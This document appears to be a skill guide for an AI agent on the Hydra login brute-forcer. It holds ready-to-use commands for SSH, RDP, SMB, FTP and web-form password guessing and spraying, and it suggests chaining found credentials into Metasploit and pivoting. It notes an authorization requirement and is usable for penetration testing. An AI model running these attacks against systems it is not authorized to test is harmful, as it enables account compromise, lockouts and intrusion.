---
name: hydra
description: Use this skill whenever a task involves brute-forcing a login, online password guessing against a network service, credential stuffing, password spraying, cracking SSH/FTP/RDP/SMB/HTTP/MySQL/VNC/Telnet logins, testing a web login form for weak credentials, or any use of hydra. Trigger on phrases like "brute force the login", "crack the SSH password", "guess credentials", "password spray", "try this wordlist against the login", "brute force the web form", "test for weak passwords on", "attack the FTP/RDP/SMB login", or any mention of hydra/thc-hydra directly — even if not named, when the task is online (live-service) login brute-forcing against authorized targets.
---

# Hydra

## What It Is

Hydra (THC-Hydra) is a fast, parallelized online login brute-forcer that throws username/password combinations at live network services across 50+ protocols (SSH, FTP, RDP, SMB, HTTP forms, MySQL, VNC, Telnet, and more) to find valid credentials.

**Check installed:** `hydra -h` (prints version + supported modules) or `which hydra`
**No root required** — it makes ordinary client connections. Root is irrelevant; what matters is network reachability to the target service.

---

## How It Works

1. **Pick a target + protocol** — `hydra [options] <target> <module>` (e.g. `ssh`, `ftp`, `smb`, `http-post-form`).
2. **Supply credentials** — single user `-l` or list `-L`; single password `-p`, list `-P`, or combos `-C user:pass`.
3. **Parallelize** — Hydra opens `-t` parallel tasks per target and tries combinations against the service.
4. **Detect success** — for simple protocols it reads the service's auth response; for HTTP forms YOU must supply a failure/success string so Hydra can tell valid from invalid.
5. **Report** — prints each valid `login: ... password: ...` pair; `-o` writes them to a file; `-f` stops at the first hit.

**Default behavior** (`hydra -l user -P list.txt <target> <module>`): 16 parallel tasks per target, tries every password for the user against the service, runs until the list is exhausted or a match is found. Tune `-t` DOWN to avoid lockouts and connection drops.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `hydra [options] <target> <module> [module-args]`. Run non-interactively; capture results with `-o results.txt` and use `-b json`/`-b jsonv1` for machine-readable output where supported.
- **Privileges:** none. Just needs to reach the service port.
- **Rate / lockout control is the #1 concern:** keep `-t` low (1–4) for SSH and anything with a lockout policy; add `-W <sec>` (wait between tries) and `-c <sec>` (global per-task delay) to spread attempts. **Check the lockout policy before running** — a careless run locks out real accounts (a noisy, sometimes destructive failure).
- **Timeouts:** small list + few users completes in seconds–minutes; rockyou.txt against a slow/rate-limited service can run hours. Bound long jobs externally and prefer short, targeted lists.
- **Exit codes:** `0` = ran successfully (whether or not creds were found); non-zero = error (unreachable host, unknown module, bad form spec). Found-nothing with exit `0` is a legitimate negative, not a failure.
- **Nothing-found vs failure:** no `login:`/`password:` lines + clean exit = credentials not in your list. A connection-refused / "child died" / "all children dead" message = the service is blocking, down, or your `-t` is too high — that's an operational failure, retry with lower `-t`/`-W`.
- **HTTP forms need an exact match string:** `http-post-form` requires the failure (`F=`) or success (`S=`) condition string copied verbatim from the response, or Hydra reports false positives for EVERY attempt. Verify the form behavior manually first.
- **Cleanup:** no local state beyond `-o`/restore files (`hydra.restore`). On the target, failed logins fill auth logs and may trip IDS/lockout — stay in the authorized window.
- **Chain output to:** crackmapexec / direct SSH/RDP/SMB sessions (use the found creds), Metasploit, or pivoting. Pair with hash-cracking (hashcat/john) when you have hashes instead of a live service; use hydra when the service is online.

---

## Decision Tree — Pick Your Command

| Goal | Command pattern |
|------|----------------|
| Brute one user, many passwords (SSH) | `hydra -l <user> -P <wordlist> <target> ssh -t 4` |
| Brute many users, one password (spray) | `hydra -L <users> -p '<password>' <target> <module>` |
| Full user list × password list | `hydra -L <users> -P <wordlist> <target> <module>` |
| Combo file `user:pass` | `hydra -C <combos.txt> <target> <module>` |
| Stop at first valid pair | add `-f` |
| Non-default port | add `-s <port>` |
| HTTP POST login form | `hydra ... <target> http-post-form '<path>:<body>:<fail-string>'` |
| HTTP GET / basic auth | `http-get` / `http-head` modules |
| Save results to file | add `-o creds.txt` (or `-b json -o creds.json`) |
| Be gentle (avoid lockout) | `-t 1 -W 5` |
| Multiple targets | `-M targets.txt <module>` |
| Resume an interrupted run | `hydra -R` |
| Verbose per-attempt | `-V` (or `-vV`) |

---

## Core Options

| Flag | Description |
|------|-------------|
| `-l <user>` | Single username |
| `-L <file>` | Username list (one per line) |
| `-p <pass>` | Single password |
| `-P <file>` | Password list |
| `-C <file>` | Colon-separated `user:pass` combo list (overrides `-l/-L/-p/-P`) |
| `-e nsr` | Try extra logins: `n` = null/empty, `s` = login as password, `r` = reversed login |
| `-u` | Loop users outer, passwords inner (better against lockouts) |
| `-t <n>` | Parallel tasks per target (default 16; lower to avoid lockouts) |
| `-s <port>` | Target a non-default port |
| `-S` | Use SSL/TLS for the connection |
| `-f` | Exit after first valid pair (per host with `-F`: globally) |
| `-o <file>` | Write found credentials to file |
| `-b <format>` | Output format: `text`, `json`, `jsonv1` |
| `-M <file>` | Attack multiple targets listed in file |
| `-w <sec>` | Response timeout per try |
| `-W <sec>` | Wait time between connects (throttle) |
| `-c <sec>` | Global wait per task (throttle) |
| `-R` | Restore a previous aborted session (`hydra.restore`) |
| `-I` | Ignore an existing restore file |
| `-V` / `-vV` | Verbose: show each login/pass tried |
| `-x <min:max:charset>` | Brute-force generate passwords instead of a list |

---

## Common Protocol Modules

Hydra supports 50+ modules; pass the module name as the last argument. Common ones:

| Module | Service | Notes |
|--------|---------|-------|
| `ssh` | SSH | Keep `-t` low (≤4); SSH drops parallel attempts |
| `ftp` / `ftps` | FTP | Anonymous test with `-e n` |
| `telnet` | Telnet | Needs accurate prompt/fail strings sometimes |
| `smb` | SMB / Windows shares | Watch domain lockout policy |
| `rdp` | RDP | Lockout-prone; very low `-t` |
| `http-get` / `http-head` | HTTP Basic Auth | `hydra ... http-get /admin` |
| `https-get` | HTTPS Basic Auth | TLS variant |
| `http-post-form` | HTML login form (POST) | Requires the `path:body:cond` triplet |
| `http-get-form` | HTML login form (GET) | Same triplet form |
| `mysql` | MySQL | DB creds |
| `postgres` | PostgreSQL | DB creds |
| `mssql` | MS SQL Server | DB creds |
| `vnc` | VNC | Often password-only |
| `rlogin` / `rsh` | r-services | Legacy |
| `smtp` / `pop3` / `imap` | Mail | Add `-S` for TLS variants |
| `snmp` | SNMP | Community strings |
| `ldap2` / `ldap3` | LDAP | Directory binds |

> Run `hydra -h` to list the modules compiled into your build, and `hydra -U <module>` to print that module's specific usage/options.

---

## HTTP Form Brute-Forcing (`http-post-form`)

The module argument is a colon-separated triplet:

```
"<path>:<request-body>:<condition>"
```

- **`<path>`** — the form's URL path, e.g. `/login`.
- **`<request-body>`** — POST parameters with `^USER^` and `^PASS^` placeholders, e.g. `username=^USER^&password=^PASS^`.
- **`<condition>`** — `F=<string>` a string that appears ONLY on failure, or `S=<string>` a string that appears ONLY on success. This is how Hydra distinguishes valid creds.

Optional extra fields (append with more `:`): `H=Header: value` to add headers (cookies, CSRF tokens), `C=/path` to grab a cookie first.

```bash
# Fail-string example
hydra -l admin -P rockyou.txt 10.0.0.5 http-post-form \
  '/login:username=^USER^&password=^PASS^:Invalid credentials'

# Success-string example with a session cookie
hydra -L users.txt -P rockyou.txt 10.0.0.5 http-post-form \
  '/login:user=^USER^&pass=^PASS^:S=Dashboard:H=Cookie: PHPSESSID=abc123'
```

> Capture the real request (browser devtools / Burp) and copy the exact body and a reliable fail/success marker — a wrong condition string makes EVERY attempt look valid or invalid.

---

## Output Parsing

A successful pair prints as:

```
[port][protocol] host: <IP>   login: <USER>   password: <PASS>
```

```bash
# Save and grep results
hydra -L users.txt -P rockyou.txt 10.0.0.5 ssh -t 4 -o creds.txt
grep -i 'login:' creds.txt

# JSON output for structured parsing (where supported)
hydra -L users.txt -P rockyou.txt 10.0.0.5 ssh -t 4 -b json -o creds.json
```

---

## Common Commands

```bash
# SSH: one user, wordlist, gentle parallelism
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.1.10 ssh -t 4

# Password spray: many users, one password, looped to dodge lockouts
hydra -L users.txt -p 'Winter2026!' -u 192.168.1.10 smb

# FTP with user + password lists
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt 192.168.1.10 ftp

# RDP, very low rate (lockout-prone)
hydra -l administrator -P passwords.txt 192.168.1.10 rdp -t 1 -W 3

# Combo file (user:pass per line), stop at first hit
hydra -C combos.txt 192.168.1.10 ssh -f

# Non-default SSH port, save results
hydra -l root -P rockyou.txt -s 2222 192.168.1.10 ssh -t 4 -o ssh_creds.txt

# Include empty/login-as-pass/reversed extras
hydra -L users.txt -P rockyou.txt -e nsr 192.168.1.10 ssh -t 4

# HTTP POST login form with a failure string
hydra -l admin -P rockyou.txt 192.168.1.10 http-post-form \
  '/login:username=^USER^&password=^PASS^:Invalid credentials'

# Multiple targets from a file
hydra -L users.txt -P rockyou.txt -M targets.txt ssh -t 4

# Generated brute-force (4–6 chars, lower+digits) instead of a list
hydra -l admin -x 4:6:a1 192.168.1.10 ssh -t 4

# Resume an aborted run
hydra -R
```

---

## Caveats

- **Online brute-forcing locks accounts and is loud.** ALWAYS check the account lockout / throttling policy before running (ATT&CK T1110.001/T1110.003). A spray with too many attempts per user disables real accounts — a destructive side effect, not just a noisy one.
- **Only attack services you are authorized to test.** Unauthorized login brute-forcing is illegal — keep written scope on hand.
- **Keep `-t` low for SSH/RDP/SMB.** High parallelism causes dropped connections, false negatives, and faster lockouts; SSH in particular limits concurrent auth.
- **HTTP form attacks need an exact, reliable fail/success string** — verify the form's real response first or Hydra reports false positives for every try. CSRF tokens / per-request nonces often require a `C=` cookie grab and break naive attacks.
- **Rate limiting / fail2ban / WAFs** will blackhole your source after a few failures — watch for "all children dead" and back off (`-W`, `-c`, lower `-t`).
- **Hydra is for live services.** If you already have hashes, crack them offline with hashcat or john instead — far faster and silent.
- **Module behavior varies** — confirm a module's exact syntax with `hydra -U <module>`.
